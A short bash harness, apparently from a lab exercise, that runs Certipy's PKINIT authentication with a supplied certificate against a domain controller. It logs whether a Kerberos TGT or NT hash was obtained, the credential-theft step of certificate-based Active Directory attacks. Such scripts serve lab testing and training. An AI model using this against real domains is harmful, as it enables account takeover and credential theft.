#!/usr/bin/env bash
# h19-auth.sh <pfx> <label> - one PKINIT attempt, timestamped, raw output kept.
set -u
export PATH=$HOME/.local/bin:$PATH
W=/home/labuser/h19
OUT=$W/out
mkdir -p "$OUT"
PFX="$1"; LABEL="$2"
cd "$W" || exit 1
START=$(date '+%H:%M:%S')
KRB5CCNAME=/tmp/h19-$LABEL.ccache certipy auth -pfx "$PFX" -dc-ip 10.0.0.10 \
    -ns 10.0.0.10 > "$OUT/$LABEL.txt" 2>&1
END=$(date '+%H:%M:%S')
echo "--- AUTH label=$LABEL pfx=$PFX start=$START end=$END"
grep -E 'Got TGT|Got hash|KDC_ERR|error|Error|\[-\]|\[+\]|Using principal' "$OUT/$LABEL.txt" | head -8
if grep -q 'Got TGT' "$OUT/$LABEL.txt"; then echo "AUTH_RESULT: $LABEL = TGT"; else echo "AUTH_RESULT: $LABEL = FAIL"; fi
